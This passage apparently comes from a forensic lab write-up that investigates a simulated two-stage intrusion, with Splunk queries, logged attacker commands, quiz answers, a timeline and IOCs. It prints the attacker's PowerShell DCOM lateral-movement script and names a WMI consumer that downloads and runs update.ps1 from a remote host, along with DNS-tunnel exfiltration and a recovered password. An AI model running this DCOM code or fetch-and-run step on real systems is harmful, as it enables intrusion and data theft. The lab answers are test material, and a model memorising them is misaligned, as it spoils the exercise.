On `FS-01`, Security Event ID `4624` at the same timestamp shows `vf-helpdesk` authenticating from `10.10.11.98` via NTLM with Logon Type `3` (Network), producing Logon ID `0xc6fa0c`. That Logon ID is directly reused as the `TargetLogonId` on a Security Event ID `4688` immediately following, showing `svchost.exe` (hosting the DCOM Server Process Launcher service) spawning `mmc.exe`, which one second later spawns `cmd.exe` to execute `hostname`, `whoami`, and `ipconfig`, redirecting output to `C:\Windows\Temp\dcom_proof.txt`. This shared Logon ID directly ties the DCOM-activated process chain to the specific network logon session that created it, confirming `MMC20.Application`'s remote instantiation and its `ExecuteShellCommand` method as the mechanism, authenticated over a Logon Type `3` session rather than an interactive or file-transfer-based logon.

```sql
# Hunt for "dcom" directly
index=* "dcom"
|table _time, CommandLine

_time	CommandLine
2026-06-16 18:55:46	"C:\Windows\System32\cmd.exe" /c hostname &gt; C:\Windows\Temp\dcom_proof.txt 2&gt;&amp;1 &amp; whoami &gt;&gt; C:\Windows\Temp\dcom_proof.txt 2&gt;&amp;1 &amp; ipconfig &gt;&gt; C:\Windows\Temp\dcom_proof.txt 2&gt;&amp;1
2026-06-16 18:55:46	"C:\Windows\System32\cmd.exe" /c hostname &gt; C:\Windows\Temp\dcom_proof.txt 2&gt;&amp;1 &amp; whoami &gt;&gt; C:\Windows\Temp\dcom_proof.txt 2&gt;&amp;1 &amp; ipconfig &gt;&gt; C:\Windows\Temp\dcom_proof.txt 2&gt;&amp;1
2026-06-16 18:55:46	ipconfig
2026-06-16 18:55:46	whoami

# Hunt for hardcode .txt DCOM artifact in PowerShell
index=* "dcom_proof.txt"  source="XmlWinEventLog:Microsoft-Windows-PowerShell/Operational"
| table  _time, ScriptBlockText

_time	ScriptBlockText
2026-06-16 18:55:45	$target = "10.10.11.173"
$mmc = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", $target)) # This is the actual DCOM call. Read it right-to-left in meaning: GetTypeFromProgID("MMC20.Application", $target) asks Windows, "find me the COM object registered under the friendly name MMC20.Application — but look for it on the machine at $target (10.10.11.173/FS-01), not on this machine." [activator]::CreateInstance(...) then actually instantiates it — this is PowerShell's way of doing what CoCreateInstance does in C. The result, stored in $mmc, is a live handle/pointer to that MMC application object now running on FS-01, controllable from this script running on WS-KBRIGGS.
$mmc.Document.ActiveView.ExecuteShellCommand(
    "C:\Windows\System32\cmd.exe",
    $null,
    "/c hostname &gt; C:\Windows\Temp\dcom_proof.txt 2&gt;&amp;1 &amp; whoami &gt;&gt; C:\Windows\Temp\dcom_proof.txt 2&gt;&amp;1 &amp; ipconfig &gt;&gt; C:\Windows\Temp\dcom_proof.txt 2&gt;&amp;1",
    "7")
"DCOM command dispatched to $target"

# Hunt for mmc.exe launches
index=* host="FS-01" "mmc.exe"
| table _time, EventID, NewProcessName, ParentProcessName, Caller_User_Name, TargetLogonId, name, EventDescription

_time	              EventID	NewProcessName	            ParentProcessName	              Caller_User_Name	TargetLogonId	name	
2026-06-16 18:55:45	4688	  C:\Windows\System32\mmc.exe	C:\Windows\System32\svchost.exe	FS-01$	          0xc6fa0c	    A new process has been created

# Correlate the LogonId with EID 4624
index=* host="FS-01" TargetLogonId="0xc6fa0c" EventID=4624
| table _time, authentication_service, IpAddress, TargetLogonId, Target_User_Name, Logon_Type

_time	                  authentication_service	IpAddress	    TargetLogonId	  Target_User_Name	Logon_Type
2026-06-16 18:55:45	    NTLM	                  10.10.11.98	  0xc6fa0c	      vf-helpdesk	      3
```

Full chain, correctly anchored:

1. 4104 (WS-KBRIGGS, 18:55:45.70) — attacker's PowerShell script requests MMC20.Application against FS-01 and calls ExecuteShellCommand.
2. 4624 (FS-01, 18:55:45) — vf-helpdesk authenticates from 10.10.11.98 via NTLM, Logon Type 3 (Network), producing Logon_ID = 0xc6fa0c.
3. 4688 (FS-01, 18:55:45) — svchost.exe (DCOM Server Process Launcher service) spawns mmc.exe, tagged with that exact same TargetLogonId = 0xc6fa0c — directly tying the DCOM-launched process to that specific logon session.
4. 4688 (FS-01, 18:55:46) — mmc.exe spawns cmd.exe running the hostname & whoami & ipconfig recon chain into dcom_proof.txt.

## DCOM Lateral Movement

**DCOM Lateral Movement (T1021.003)** — abusing remotely-instantiable COM objects with code-execution methods

The general primitive: any DCOM-activatable object exposing a method that can execute arbitrary commands (shell, script, or process launch) becomes a lateral movement vector once an attacker holds valid credentials, no exploit or malware delivery required, since the transport and activation are legitimate Windows machinery. `MMC20.Application` with its `ExecuteShellCommand` method is this lab's specific variant, mirroring how other well-known DCOM objects (`ShellWindows`, `ShellBrowserWindow`, `Excel.Application`) serve the same role via their own exposed methods.

**Forensic signature (generalizable across variants):** a network logon (`4624`, Logon Type `3`, NTLM or Kerberos) on the target host produces a Logon ID that gets reused as `TargetLogonId` on a subsequent `4688` showing `svchost.exe` (DCOM Server Process Launcher) spawning the COM server process, which then spawns the actual command interpreter. That shared Logon ID is what ties the DCOM activation to the resulting process chain, since DCOM itself leaves no direct "activation" event in the standard Security log, you're correlating around it rather than on it directly.

# Act 2 Collection and Exfiltration

Q25- The attacker hid the collected data in an NTFS alternate data stream before exfiltration. What is the full file:stream path of the ADS that was written?

Answer: `C:\Users\Public\Documents\WinUpdate.log:store`

Reason: The attacker hid collected data from PowerShell in an NTFS Alternate Data Stream (ADS) at `C:\Users\Public\Documents\WinUpdate.log:store`, identified via Sysmon Event ID `15` (`FileCreateStreamHash`) on `WS-KBRIGGS`/`FS-01` at `2026-06-16 19:05:28`, where `powershell.exe` (ProcessGuid `{c73af8d8-9abf-6a31-6b0d-000000005f00}`) wrote both to the visible carrier file `C:\Users\Public\Documents\WinUpdate.log` and its non-default `:store` stream. An ADS lets a second, hidden data fork attach to an ordinary file on NTFS without altering the visible file's reported size or content in Explorer or a basic directory listing, making `WinUpdate.log` present as an innocuous log file while the actual collected data resides in the `store` stream. The naming choice mimics a legitimate Windows Update artifact, consistent with the attacker's other naming pretexts in this intrusion (e.g. `SystemPerfConsumer`/`SystemPerfMonitor` for the WMI persistence objects). This supports MITRE ATT&CK technique T1564.004 (Hide Artifacts: NTFS File Attributes).

```sql
index=* EventID=15
|table _time, Image, TargetFilename, ProcessGuid
```

![image.png](image%2016.png)

Q26- The staged data was exfiltrated via DNS tunneling. What is the attacker-controlled domain the encoded data was tunneled to?

Answer: `exfil.c2lab`

Reason: The data staged in the `WinUpdate.log:store` ADS was exfiltrated via DNS tunneling to the attacker-controlled domain `exfil.c2lab`. Sysmon Event ID `22` (DnsQuery) events, filtered by the identical ProcessGuid (`{c73af8d8-9abf-6a31-6b0d-000000005f00}`) belonging to the same `powershell.exe` instance that wrote the ADS, show a sequence of DNS queries beginning at `2026-06-16 20:20:06` and continuing at roughly 11-12 second intervals, each `QueryName` consisting of an encoded data chunk followed by a sequential index (`.0.`, `.1.`, `.2.` ... `.10.`) and the domain `exfil.c2lab`. This chunk-numbering scheme is a classic DNS tunneling pattern, splitting data too large for a single DNS label/query into an ordered sequence of subdomain labels so the receiving authoritative server for `exfil.c2lab` can reassemble the payload in order. The domain isn't a valid public top-level domain, confirming attacker-controlled infrastructure used purely for this exfiltration channel. This supports MITRE ATT&CK technique T1048.003 (Exfiltration Over Alternative Protocol) via T1071.004 (Application Layer Protocol: DNS) tunneling.

```sql
index=* "{c73af8d8-9abf-6a31-6b0d-000000005f00}" EventID=22
|table _time, QueryName
```

![image.png](image%2017.png)

Q27- How many DNS queries did the malware issue to the attacker domain to carry out this exfiltration?

Answer: 45

Reason: The malware issued a total of 45 Sysmon Event ID `22` (DnsQuery) events to `exfil.c2lab`, filtered to the same `powershell.exe` process (ProcessGuid `{c73af8d8-9abf-6a31-6b0d-000000005f00}`) responsible for staging and exfiltrating the ADS-hidden data. Each query represents one sequentially-numbered, encoded data chunk, consistent with the chunk-indexing pattern (`.0.` through at least `.10.`) observed earlier, with the full run of 45 queries carrying the complete tunneled payload from `WinUpdate.log:store` to the attacker's domain. This supports MITRE ATT&CK technique T1048.003 (Exfiltration Over Alternative Protocol) via T1071.004 (Application Layer Protocol: DNS) tunneling.

```sql
index=* "{c73af8d8-9abf-6a31-6b0d-000000005f00}" EventID=22 "exfil.c2lab"
|stats count by EventID
```

Q28- Base64-decode the data label of the FIRST DNS-tunnel query (sequence 0). What file format does the recovered file signature identify the exfiltrated archive as?

Answer: ZIP

Reason: Base64-decoding the data label from the first DNS-tunnel query (`sequence .0.`), `UEsDBBQAAAAIAFhNw1yyHirc2xMAAAEWAAAlAAAAQ2xpZ`, in CyberChef and running the decoded bytes through a "`Detect File Type`" operation identifies the recovered signature as a PKZIP Archive. The decoded bytes begin with the magic bytes `50 4B 03 04` (`PK\x03\x04`), the standard local file header signature for the ZIP archive format, confirming that the exfiltrated payload staged in the `WinUpdate.log:store` alternate data stream and tunneled out via DNS was a ZIP-compressed archive before being Base64-encoded and split into sequential DNS query labels.

![image.png](image%2018.png)

# Attack Chain

| Time (UTC) | Stage | Detail | MITRE |
| --- | --- | --- | --- |
| 2026-06-08 17:45:27 | Initial Access | Malicious "DataVault Analytics" branded USB mass-storage device connected to Kevin Briggs' home PC (`USBSTOR` Installed, serial 8622981030287747118) | T1091 |
| 2026-06-08 17:45:38 | Execution | Kevin double-clicks disguised launcher `E:\Q2_BONUS_STRUCTURE.XLSX.LNK` | T1204.002 |
| 2026-06-08 17:45:42 | Execution / Defense Evasion | Loader copies itself to `%Temp%\LPNPYDZ.EXE` and runs, dropping hidden RAT payload `C:\GPBOT\ULHFXDAUW.LFU` (`SHA-256` `EC6EF5...FBAD3`) | T1574, T1027 |
| 2026-06-08 17:45:42+ | Execution | `rundll32.exe` loads payload DLL, invokes export `RAFlush` | T1218.011 |
| 2026-06-08 ~17:45 | Persistence | Autostart value `EvtMgr` written to `HKCU\...\Run` | T1547.001 |
| 2026-06-08 17:46:46 | Command and Control | Primary HTTP beacon to `107.163.56.250:18963`/main.php (Firefox 3.6.15/zh-CN UA) | T1071.001 |
| 2026-06-08 17:46:40 | Credential Access (artifact) | UsernameHint `VireoFinancial\kbriggs` written for RDP destination `10.10.11.98` | T1552 |
| 2026-06-08 17:48:02 | Collection / Exfiltration | Keylogged RDP credentials sent to dedicated channel `107.163.241.226:16300`/wd.asp?oq=... | T1056.001, T1041 |
| 2026-06-08 (decoded) | Credential Access | Custom Base64+case-flip cipher reversed; decoded record: `10.10.11.98` - Remote Desktop Connection----[]User2026[E] | T1027 |
| 2026-06-16 17:06:18–25 | Initial Access (Act 2) | Stolen credential used to RDP into `WS-KBRIGGS` from `18.156.120.252` (Logon Type 3→7) | T1078, T1021.001 |
| 2026-06-16 17:51:59 | Credential Access | `Groups.xml` read from `SYSVOL`, GPO `{15F2AEEC-D1E7-4500-BAEA-4AC15ADEDFF6}` | T1552.006 |
| 2026-06-16 (decrypted) | Credential Access | GPP credential recovered: `vf-helpdesk:Admin@2026` | T1552.006 |
| 2026-06-16 18:50:08–16 | Persistence | Fileless WMI subscription installed on `WS-KBRIGGS`: filter `SystemPerfMonitor` + consumer `SystemPerfConsumer` (`CommandLineEventConsumer`) + binding | T1546.003 |
| 2026-06-16 18:50:08 | Command and Control | WMI consumer configured to download/execute `http://18.156.120.252:8080/update.ps1` | T1059.001 |
| 2026-06-16 18:55:16 | Lateral Movement | `net use \\10.10.11.173\C$` `/user:FS-01\vf-helpdesk` — credential reuse against `FS-01` | T1021.002, T1078 |
| 2026-06-16 18:55:45 | Lateral Movement | Remote DCOM instantiation of `MMC20.Application` against `FS-01`; ExecuteShellCommand runs recon (hostname/whoami/ipconfig) via `mmc.exe`→`cmd.exe`, NTLM Logon Type 3 (Logon_ID 0xc6fa0c shared across 4624/4688) | T1021.003 |
| 2026-06-16 19:05:28 | Collection / Defense Evasion | Staged data hidden in ADS `C:\Users\Public\Documents\WinUpdate.log:store` | T1564.004 |
| 2026-06-16 20:20:06–21:59 | Exfiltration | 45 DNS queries tunnel the ADS payload to attacker domain `exfil.c2lab`; first chunk decodes to a ZIP (PK\x03\x04) archive | T1071.004, T1048.003 |

## Attack Tree

```sql
Gh0stNet Intrusion — Vireo Financial Group
│
├── [Act 1: Home PC Compromise — homepc.E01 / homepc.pcap]
│   │
│   ├── [Initial Access]
│   │   └── Branded "DataVault Analytics" USB inserted (2026-06-08 17:45:27) ← pretext from conference booth
│   │
│   ├── [Execution]
│   │   ├── E:\Q2_BONUS_STRUCTURE.XLSX.LNK double-clicked (17:45:38) ← disguised launcher
│   │   └── %Temp%\LPNPYDZ.EXE dropped + run (17:45:42) ← self-copy loader
│   │
│   ├── [Defense Evasion / Persistence]
│   │   ├── C:\GPBOT\ULHFXDAUW.LFU dropped (hidden Gh0st/Farfli DLL, sk section)
│   │   ├── rundll32.exe → export RAFlush
│   │   └── HKCU\...\Run\EvtMgr ← autostart persistence
│   │
│   ├── [Command and Control]
│   │   └── 107.163.56[.]250:18963/main.php ← primary beacon (fallbacks: .249:18530, .251:6658)
│   │
│   └── [Credential Access / Collection / Exfiltration]
│       ├── Keylogger captures RDP session to 10.10.11[.]98
│       ├── Custom Base64 + case-flip cipher → 107.163.241[.]226:16300/wd.asp?oq= (17:48:02)
│       ├── Decoded: "10.10.11.98 - Remote Desktop Connection----[]User2026[E]" ← empty username
│       └── UsernameHint registry (17:46:40) → VireoFinancial\kbriggs ← recovers missing username
│
└── [Act 2: Corporate Intrusion — VireoFinancial.local / Splunk]
    │
    ├── [Initial Access]
    │   └── Stolen cred used for RDP → WS-KBRIGGS from 18.156.120[.]252 (2026-06-16 17:06:18) ← Logon Type 3→7
    │
    ├── [Credential Access]
    │   ├── SYSVOL Groups.xml read (17:51:59) ← GPO {15F2AEEC-D1E7-4500-BAEA-4AC15ADEDFF6}
    │   └── Decrypted GPP cred: vf-helpdesk : Admin@2026
    │
    ├── [Persistence]
    │   └── WMI permanent event subscription (18:50:08-16)
    │       ├── EID19 Filter: SystemPerfMonitor (uptime 200-320s trigger)
    │       ├── EID20 Consumer: SystemPerfConsumer → powershell IEX DownloadString
    │       │        http://18.156.120[.]252:8080/update.ps1
    │       └── EID21 Binding: links filter → consumer
    │
    ├── [Lateral Movement]
    │   ├── net use \\10.10.11.173\C$ /user:FS-01\vf-helpdesk (18:55:16) ← cred reuse
    │   └── DCOM: MMC20.Application instantiated remotely against FS-01 (18:55:45)
    │            ├── svchost.exe(DCOM launcher) → mmc.exe (Logon_ID 0xc6fa0c, NTLM Type 3)
    │            └── mmc.exe → cmd.exe: hostname & whoami & ipconfig → dcom_proof.txt
    │
    └── [Collection / Exfiltration]
        ├── Data staged in ADS: C:\Users\Public\Documents\WinUpdate.log:store (19:05:28)
        └── DNS tunneling → exfil.c2lab, 45 queries (20:20:06-20:21:59)
                 └── chunk .0. decodes → PK\x03\x04 (ZIP archive)
```

# Artifacts

| Category | Type | Value |
| --- | --- | --- |
| Host | USB Serial Number | `8622981030287747118` |
|  | USB Friendly Name | `DATAVAULT` |
| Files | Malicious Shortcut | `E:\Q2_BONUS_STRUCTURE.XLSX.LNK` |
|  | Loader (Temp copy) | `C:\Users\Kevin\AppData\Local\Temp\LPNPYDZ.EXE` |
|  | RAT Payload (hidden) | `C:\GPBOT\ULHFXDAUW.LFU` |
| Hashes | RAT Payload SHA-256 | `EC6EF50587A847D4A655E9BFC5C1AEE4078005C0774A3E6FA23949CC4D8FBAD3` |
| PE Metadata | Export | `RAFlush` |
| PE  | Non-standard Section | `sk` |
| PE  | Compile Timestamp | `2015-10-15 05:05:05 UTC` |
| Persistence | Registry Run Value (Act 1) | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\EvtMgr` |
|  | WMI Filter (Act 2) | `SystemPerfMonitor` |
|  | WMI Consumer (Act 2) | `SystemPerfConsumer` |
| Network | Primary C2 | `107.163.56[.]250:18963` |

# Lab Insights

- Living-off-the-land abuse clusters around subsystems defenders check least, not subsystems that are inherently more powerful. This intrusion deliberately rotated through WMI eventing (persistence), DCOM (lateral movement), and NTFS ADS (data hiding) — three built-in Windows features that exist for legitimate management/interop purposes and that most SOC playbooks under-instrument compared to the "obvious" checks (scheduled tasks, services, PsExec). The technique choice itself is a detection-maturity probe.
- A shared session/process identifier beats timestamp correlation every time. Proving the DCOM lateral movement required moving past "these events happened in the same second" to matching an exact Logon_ID (0xc6fa0c) across a 4624 logon and a 4688 process-creation event — the same underlying discipline as the ProcessGuid/RunspaceId/CorrelationId pivots used elsewhere, now extended to native Windows Security auditing rather than just Sysmon.
- Sysmon's default noise-reduction exclusions can blind an investigation to a legitimate-looking parent process being abused. The svchost.exe → mmc.exe DCOM launch hop never appeared in Sysmon at all (likely filtered by a standard config exclusion on svchost.exe as parent), and only Security Event ID 4688 preserved it — meaning single-source reliance on Sysmon alone would have left the true origin of the lateral movement invisible.
- Custom obfuscation schemes are rarely novel cryptography — they're standard primitives (Base64) wrapped in a small, deterministic post-processing pass. The keylog exfil "cipher" was ordinary Base64 plus a padding-character swap and a full-string case flip; the difficulty was entirely in correctly reading branch direction in disassembly (jnz), not in the underlying scheme's complexity.
- An artifact proving intent is not the same as an artifact proving success. The UsernameHint registry value recovered the attacker's typed username but only demonstrates a connection attempt was made — a distinction worth stating explicitly in any writeup rather than implying confirmed authentication.
- Chained credential reuse is the connective tissue of the entire corporate intrusion. A single GPP-recovered local admin credential (vf-helpdesk) was reused across SMB share mapping, DCOM/NTLM authentication, and implicitly enabled every downstream action on FS-01 — one credential exposure cascaded into the entire lateral movement and collection phase.